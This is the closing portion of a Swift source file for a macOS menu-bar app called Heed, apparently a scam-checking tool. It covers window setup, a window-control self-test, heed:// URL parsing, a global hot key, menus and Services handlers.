            w.appearance = NSAppearance(named: .darkAqua)
            w.backgroundColor = Self.windowBG
            w.isReleasedWhenClosed = false
            w.contentMinSize = NSSize(width: 440, height: 520)
            w.setContentSize(NSSize(width: 480, height: 680))
            if !w.setFrameUsingName("HeedSettingsWindow") || !NSScreen.screens.contains(where: { $0.visibleFrame.intersects(w.frame) }) { w.center() }
            w.setFrameAutosaveName("HeedSettingsWindow")
            settingsWindow = w
        }
        present(settingsWindow)
    }

    /// Opens the main window and tries the controls people use, so a window that quietly lost full screen, zoom or minimize shows up in a test.
    private func runWindowReport(to path: String) {
        var out: [String] = []
        func note(_ t: String) { out.append(t) }
        func menuState() {
            NSApp.mainMenu?.update()
            for top in NSApp.mainMenu?.items ?? [] {
                for it in top.submenu?.items ?? [] where ["Enter Full Screen", "Exit Full Screen", "Zoom", "Minimize", "Close Window", "Tile Window to Left of Screen", "Tile Window to Right of Screen"].contains(it.title) || it.title.contains("Full Screen") {
                    note("menu \(top.title) > \(it.title): enabled=\(it.isEnabled)")
                }
            }
        }
        func finish() { try? out.joined(separator: "\n").appending("\n").write(toFile: path, atomically: true, encoding: .utf8); NSApp.terminate(nil) }
        showWindow()
        DispatchQueue.main.asyncAfter(deadline: .now() + 1.0) {
            guard let w = self.window else { note("no window"); finish(); return }
            note("collectionBehavior=\(w.collectionBehavior.rawValue) fullScreenPrimary=\(w.collectionBehavior.contains(.fullScreenPrimary)) fullScreenAuxiliary=\(w.collectionBehavior.contains(.fullScreenAuxiliary)) fullScreenNone=\(w.collectionBehavior.contains(.fullScreenNone)) fullScreenAllowsTiling=\(w.collectionBehavior.contains(.fullScreenAllowsTiling))")
            note("key=\(w.isKeyWindow) visible=\(w.isVisible) resizable=\(w.styleMask.contains(.resizable)) activationPolicy=\(NSApp.activationPolicy().rawValue)")
            for (name, b) in [("close", NSWindow.ButtonType.closeButton), ("minimize", .miniaturizeButton), ("green", .zoomButton)] {
                note("button \(name): enabled=\(w.standardWindowButton(b)?.isEnabled ?? false)")
            }
            menuState()
            let startFrame = w.frame
            w.zoom(nil)
            DispatchQueue.main.asyncAfter(deadline: .now() + 0.8) {
                note("zoom: frame changed=\(w.frame != startFrame) isZoomed=\(w.isZoomed)")
                w.zoom(nil)
                DispatchQueue.main.asyncAfter(deadline: .now() + 0.8) {
                    w.toggleFullScreen(nil)
                    DispatchQueue.main.asyncAfter(deadline: .now() + 2.5) {
                        note("fullscreen entered=\(w.styleMask.contains(.fullScreen))")
                        menuState()
                        w.toggleFullScreen(nil)
                        DispatchQueue.main.asyncAfter(deadline: .now() + 2.5) {
                            note("fullscreen left=\(!w.styleMask.contains(.fullScreen))")
                            w.miniaturize(nil)
                            DispatchQueue.main.asyncAfter(deadline: .now() + 1.2) {
                                note("minimize: miniaturized=\(w.isMiniaturized)")
                                _ = self.applicationShouldHandleReopen(NSApp, hasVisibleWindows: false)
                                DispatchQueue.main.asyncAfter(deadline: .now() + 1.2) {
                                    note("reopen after minimize: miniaturized=\(w.isMiniaturized) visible=\(w.isVisible)")
                                    w.performClose(nil)
                                    DispatchQueue.main.asyncAfter(deadline: .now() + 0.8) {
                                        note("close: visible=\(w.isVisible) policy=\(NSApp.activationPolicy().rawValue)")
                                        _ = self.applicationShouldHandleReopen(NSApp, hasVisibleWindows: false)
                                        DispatchQueue.main.asyncAfter(deadline: .now() + 1.2) {
                                            let w2 = self.window
                                            note("reopen after close: visible=\(w2?.isVisible ?? false) sameWindow=\(w2 === w) collectionBehavior=\(w2?.collectionBehavior.rawValue ?? 0)")
                                            menuState()
                                            finish()
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    /// Opening Heed again while it is already running brings its window back.
    func applicationShouldHandleReopen(_ sender: NSApplication, hasVisibleWindows flag: Bool) -> Bool {
        showWindow(); return true
    }

    enum HeedURLAction { case text(String), file(URL), missingFile, none }

    /// Parses heed://check?text=... or heed://check?file=... strictly for read-only inspection (never opens/mounts/executes).
    static func parseHeedURL(_ url: URL) -> HeedURLAction {
        guard url.scheme?.lowercased() == "heed",
              let comps = URLComponents(url: url, resolvingAgainstBaseURL: false),
              comps.host?.lowercased() == "check" else { return .none }
        if let val = comps.queryItems?.first(where: { $0.name == "text" || $0.name == "url" })?.value {
            let trimmed = val.trimmingCharacters(in: .whitespacesAndNewlines)
            if !trimmed.isEmpty { return .text(String(trimmed.prefix(50_000))) }
        }
        if let file = comps.queryItems?.first(where: { $0.name == "file" })?.value {
            let trimmed = file.trimmingCharacters(in: .whitespacesAndNewlines)
            guard !trimmed.isEmpty, trimmed.hasPrefix("/") else { return .missingFile }
            let fileURL = URL(fileURLWithPath: trimmed).standardizedFileURL
            let kind = FileInspector.entryKind(at: fileURL.path)
            guard kind == .regular || kind == .directory else { return .missingFile }
            return .file(fileURL)
        }
        return .none
    }

    /// Dragging a file onto Heed's Dock icon, choosing Open With -> Heed, or opening a heed://check?text=... URL from Shortcuts or StillSentry.
    func application(_ application: NSApplication, open urls: [URL]) {
        guard let first = urls.first else { return }
        if first.scheme?.lowercased() == "heed" {
            switch Self.parseHeedURL(first) {
            case .text(let val):
                model.note = ""; model.showingFile = false; model.text = val; model.check(); showWindow()
            case .file(let fileURL):
                showWindow(); model.checkAnything(url: fileURL)
            case .missingFile:
                showWindow(); model.note = "Heed could not find that file to inspect."
            case .none:
                showWindow()
            }
            return
        }
        guard first.isFileURL else { showWindow(); return }
        let kind = FileInspector.entryKind(at: first.path)
        guard kind != .missing else { showWindow(); return }
        showWindow(); model.checkAnything(url: first)
    }

    /// One normal window: it can be moved, resized and minimized, and it remembers where you left it.
    private func showWindow() {
        popover.performClose(nil)
        if window == nil {
            let host = NSHostingController(rootView: ContentView(model: model))
            let w = NSWindow(contentViewController: host)
            w.title = "Heed"
            w.styleMask = [.titled, .closable, .miniaturizable, .resizable, .fullSizeContentView]
            w.titlebarAppearsTransparent = true; w.titleVisibility = .hidden
            w.isMovableByWindowBackground = true
            w.appearance = NSAppearance(named: .darkAqua)
            w.backgroundColor = Self.windowBG
            w.isReleasedWhenClosed = false
            // Say it outright: left at the default, the green button and View > Enter Full Screen can come up greyed out.
            w.collectionBehavior = [.fullScreenPrimary, .fullScreenAllowsTiling]
            w.contentMinSize = NSSize(width: 440, height: 560)
            w.setContentSize(NSSize(width: 500, height: 640))
            if !w.setFrameUsingName("HeedMainWindow") || !NSScreen.screens.contains(where: { $0.visibleFrame.intersects(w.frame) }) { w.center() }
            w.setFrameAutosaveName("HeedMainWindow")
            w.level = model.keepOnTop ? .floating : .normal
            window = w
        }
        window?.level = model.keepOnTop ? .floating : .normal
        present(window)
    }

    /// Control-Option-H from any app: check what you just copied. Uses a system hot key, so it needs no extra permission.
    private var hotKey: EventHotKeyRef?
    private func registerHotKey() {
        var spec = EventTypeSpec(eventClass: OSType(kEventClassKeyboard), eventKind: UInt32(kEventHotKeyPressed))
        InstallEventHandler(GetApplicationEventTarget(), { _, _, userData in
            guard let userData = userData else { return noErr }
            let me = Unmanaged<AppDelegate>.fromOpaque(userData).takeUnretainedValue()
            DispatchQueue.main.async { me.showWindow(); me.model.checkClipboard() }
            return noErr
        }, 1, &spec, Unmanaged.passUnretained(self).toOpaque(), nil)
        RegisterEventHotKey(UInt32(kVK_ANSI_H), UInt32(controlKey | optionKey), EventHotKeyID(signature: OSType(0x48454544), id: 1), GetApplicationEventTarget(), 0, &hotKey)
    }

    /// The small panel under the menu bar icon. It stays open while you drag a file in from somewhere else; click the icon to close it.
    private lazy var popover: NSPopover = {
        let p = NSPopover()
        p.delegate = self
        p.behavior = .applicationDefined
        p.appearance = NSAppearance(named: .darkAqua)
        let host = NSHostingController(rootView: ContentView(model: model, inPopover: true))
        host.sizingOptions = [] // the size is the one chosen in Settings, not what the content asks for
        p.contentViewController = host
        p.contentSize = model.panelSize
        return p
    }()

    private func showPopover() {
        guard let button = item.button else { return showWindow() }
        NSApp.activate(ignoringOtherApps: true)
        var size = model.panelSize
        if let screen = button.window?.screen { size.height = min(size.height, screen.visibleFrame.height - 24) } // never taller than the screen
        popover.contentSize = size
        popover.show(relativeTo: button.bounds, of: button, preferredEdge: .minY)
        popover.contentViewController?.view.window?.makeKey()
    }

    @objc private func toggle() {
        guard item.button != nil else { return showWindow() }
        let event = NSApp.currentEvent
        if event?.type == .rightMouseUp || event?.modifierFlags.contains(.control) == true { return showStatusMenu() }
        if openNudged() { return } // a click on the dot opens Heed with that copy
        if popover.isShown { popover.performClose(nil); return }
        if let w = window, w.isVisible { if NSApp.isActive && w.isKeyWindow { w.orderOut(nil) } else { showWindow() }; return }
        showPopover()
    }

    private func showStatusMenu() {
        let m = NSMenu()
        if model.listening {
            m.addItem(withTitle: "● Stop Listening", action: #selector(listenLive), keyEquivalent: "").target = self
            m.addItem(.separator())
        }
        m.addItem(withTitle: "Paste and Check", action: #selector(pasteAndCheck), keyEquivalent: "").target = self
        m.addItem(withTitle: "Look at Screen Area…", action: #selector(lookAtArea), keyEquivalent: "").target = self
        m.addItem(withTitle: "Choose File…", action: #selector(openFile), keyEquivalent: "").target = self
        if !model.listening { m.addItem(withTitle: "Listen Live", action: #selector(listenLive), keyEquivalent: "").target = self }
        m.addItem(.separator())
        m.addItem(withTitle: "Open Heed in a Window", action: #selector(openWindow), keyEquivalent: "").target = self
        m.addItem(withTitle: "Settings…", action: #selector(showSettings), keyEquivalent: "").target = self
        Updates.addMenuItem(to: m)
        m.addItem(withTitle: "About Heed", action: #selector(showAbout), keyEquivalent: "").target = self
        m.addItem(.separator())
        m.addItem(withTitle: "Quit Heed", action: #selector(NSApplication.terminate(_:)), keyEquivalent: "")
        item.menu = m; item.button?.performClick(nil); item.menu = nil
    }

    @objc private func openWindow() { showWindow() }

    private var aboutWindow: NSWindow?

    @objc func showAbout() {
        popover.performClose(nil)
        if aboutWindow == nil {
            let w = NSWindow(contentViewController: NSHostingController(rootView: AboutView()))
            w.title = "About Heed"; w.styleMask = [.titled, .closable, .fullSizeContentView]
            w.titlebarAppearsTransparent = true; w.titleVisibility = .hidden
            w.isMovableByWindowBackground = true
            w.appearance = NSAppearance(named: .darkAqua); w.backgroundColor = Self.windowBG; w.isReleasedWhenClosed = false; w.center()
            aboutWindow = w
        }
        present(aboutWindow)
    }

    /// While a Heed window is open it behaves like any Mac app, with the menu bar at the top and a Dock icon.
    private func present(_ w: NSWindow?) {
        NSApp.setActivationPolicy(.regular)
        NSApp.activate(ignoringOtherApps: true)
        w?.makeKeyAndOrderFront(nil)
    }

    func popoverDidClose(_ notification: Notification) {
        if window?.isVisible != true { model.stopReadAloud() }
    }

    private func afterClose(_ closing: NSWindow?) {
        if closing === window && !popover.isShown { model.stopReadAloud() }
        DispatchQueue.main.async {
            if UserDefaults.standard.bool(forKey: "heed-dock") { return }
            if [self.window, self.settingsWindow, self.aboutWindow].contains(where: { $0 !== closing && ($0?.isVisible == true || $0?.isMiniaturized == true) }) { return }
            NSApp.setActivationPolicy(.accessory)
        }
    }

    @objc func newCheck() { showWindow(); model.clear() }
    @objc func pasteAndCheck() { showWindow(); model.checkClipboard() }
    /// Smart Command-V: if the clipboard holds a Finder-copied file or screenshot image (and no plain text),
    /// inspect it right away instead of doing nothing inside the text field; otherwise paste text normally.
    @objc func smartPaste(_ sender: Any?) {
        let pb = NSPasteboard.general
        let hasFile = (pb.readObjects(forClasses: [NSURL.self], options: [.urlReadingFileURLsOnly: true]) as? [URL])?.first != nil
        let hasText = !(pb.string(forType: .string) ?? "").isEmpty
        if hasFile || (!hasText && NSImage(pasteboard: pb) != nil) {
            model.checkClipboard()
            return
        }
        NSApp.sendAction(#selector(NSText.paste(_:)), to: nil, from: sender)
    }
    @objc func openFile() { showWindow(); model.chooseFile() }
    @objc func lookAtArea() { showWindow(); model.lookAtScreen(.part) }
    @objc func lookAtWindow() { showWindow(); model.lookAtScreen(.window) }
    @objc func lookAtWholeScreen() { showWindow(); model.lookAtScreen(.whole) }
    @objc func listenLive() { showWindow(); model.toggleListening() }
    @objc func saveFamilyCard() { showWindow(); model.saveFamilyCardPDF() }
    @objc func openPrivacy() { showWindow(); model.showPrivacy = true; model.showAfter = false; model.showSetup = false }
    @objc func openLearn() { NSWorkspace.shared.open(URL(string: "https://stillsentry.com/learn/")!) }
    @objc func openTraining() { NSWorkspace.shared.open(URL(string: "https://stillsentry.com/training/")!) }
    @objc func openTools() { NSWorkspace.shared.open(URL(string: "https://stillsentry.com/tools/")!) }

    /// Without a menu bar Command-V, Command-C and Command-W do nothing, so give the app the standard few.
    private static func buildMenu() {
        let main = NSMenu()
        func add(_ title: String, _ items: [(String, Selector, String)]) {
            let top = NSMenuItem(); main.addItem(top)
            let m = NSMenu(title: title); top.submenu = m
            for (t, sel, key) in items { if t == "-" { m.addItem(.separator()) } else { m.addItem(withTitle: t, action: sel, keyEquivalent: key) } }
        }
        add("Heed", [("About Heed", #selector(AppDelegate.showAbout), ""), ("-", #selector(AppDelegate.showAbout), ""), ("Settings…", #selector(AppDelegate.showSettings), ","),
                     ("-", #selector(AppDelegate.showAbout), ""), ("Hide Heed", #selector(NSApplication.hide(_:)), "h"), ("Quit Heed", #selector(NSApplication.terminate(_:)), "q")])
        if let heed = main.items.first?.submenu { Updates.addMenuItem(to: heed, at: 1) }
        add("File", [("New Check", #selector(AppDelegate.newCheck), "n"), ("Choose File…", #selector(AppDelegate.openFile), "o"), ("Paste and Check", #selector(AppDelegate.pasteAndCheck), "V"),
                     ("-", #selector(AppDelegate.showAbout), ""),
                     ("Look at Screen Area", #selector(AppDelegate.lookAtArea), "S"), ("Look at a Window", #selector(AppDelegate.lookAtWindow), ""), ("Look at Whole Screen", #selector(AppDelegate.lookAtWholeScreen), ""),
                     ("Listen Live", #selector(AppDelegate.listenLive), "l"),
                     ("Save Family Safety Card (PDF)…", #selector(AppDelegate.saveFamilyCard), ""),
                     ("-", #selector(AppDelegate.showAbout), ""), ("Who Can See or Hear This Mac?", #selector(AppDelegate.openPrivacy), ""), ("Close Window", #selector(NSWindow.performClose(_:)), "w")])
        add("Edit", [("Undo", Selector(("undo:")), "z"), ("Redo", Selector(("redo:")), "Z"), ("Cut", #selector(NSText.cut(_:)), "x"),
                     ("Copy", #selector(NSText.copy(_:)), "c"), ("Paste", #selector(AppDelegate.smartPaste(_:)), "v"), ("Select All", #selector(NSText.selectAll(_:)), "a")])
        add("View", [("Enter Full Screen", #selector(NSWindow.toggleFullScreen(_:)), "f")])
        if let fs = main.items.last?.submenu?.items.first { fs.keyEquivalentModifierMask = [.command, .control] }
        add("Window", [("Minimize", #selector(NSWindow.performMiniaturize(_:)), "m"), ("Zoom", #selector(NSWindow.performZoom(_:)), "")])
        NSApp.windowsMenu = main.items.last?.submenu
        add("Help", [("Learn the Tricks", #selector(AppDelegate.openLearn), ""), ("Free Training", #selector(AppDelegate.openTraining), ""), ("Free Web Tools", #selector(AppDelegate.openTools), "")])
        NSApp.mainMenu = main
    }

    /// Services menu entry for selected text or URLs. Reads only what you selected, only when you choose it.
    @objc func checkTextWithHeed(_ pboard: NSPasteboard, userData: String, error: AutoreleasingUnsafeMutablePointer<NSString>) {
        if let s = pboard.string(forType: .string), !s.isEmpty {
            model.note = ""; model.showingFile = false; model.text = s; model.check(); showWindow(); return
        }
        if let u = pboard.string(forType: .URL), !u.isEmpty {
            model.note = ""; model.showingFile = false; model.text = u; model.check(); showWindow()
        }
    }

    /// Services menu entry for an image copied/selected in Mail, Messages, or Preview.
    @objc func checkImageWithHeed(_ pboard: NSPasteboard, userData: String, error: AutoreleasingUnsafeMutablePointer<NSString>) {
        guard let img = NSImage(pasteboard: pboard) else { return }
        showWindow(); model.checkPicture(img)
    }

    /// Services menu entry for a file chosen in Finder.
    @objc func checkFileWithHeed(_ pboard: NSPasteboard, userData: String, error: AutoreleasingUnsafeMutablePointer<NSString>) {
        guard let url = (pboard.readObjects(forClasses: [NSURL.self], options: [.urlReadingFileURLsOnly: true]) as? [URL])?.first,
              url.isFileURL, FileInspector.entryKind(at: url.path) != .missing else { return }
        showWindow(); model.checkAnything(url: url)
    }

    /// A speech bubble with a pause mark cut out, drawn in one color so macOS can tint it.
    static func menuIcon() -> NSImage {
        let image = NSImage(size: NSSize(width: 18, height: 18), flipped: false) { rect in
            NSColor.black.setFill(); HeedMark.glyph(in: rect, scale: 1.0); return true
        }
        image.isTemplate = true
        return image
    }
}

let app = NSApplication.shared
let delegate = AppDelegate()
app.delegate = delegate
app.run()
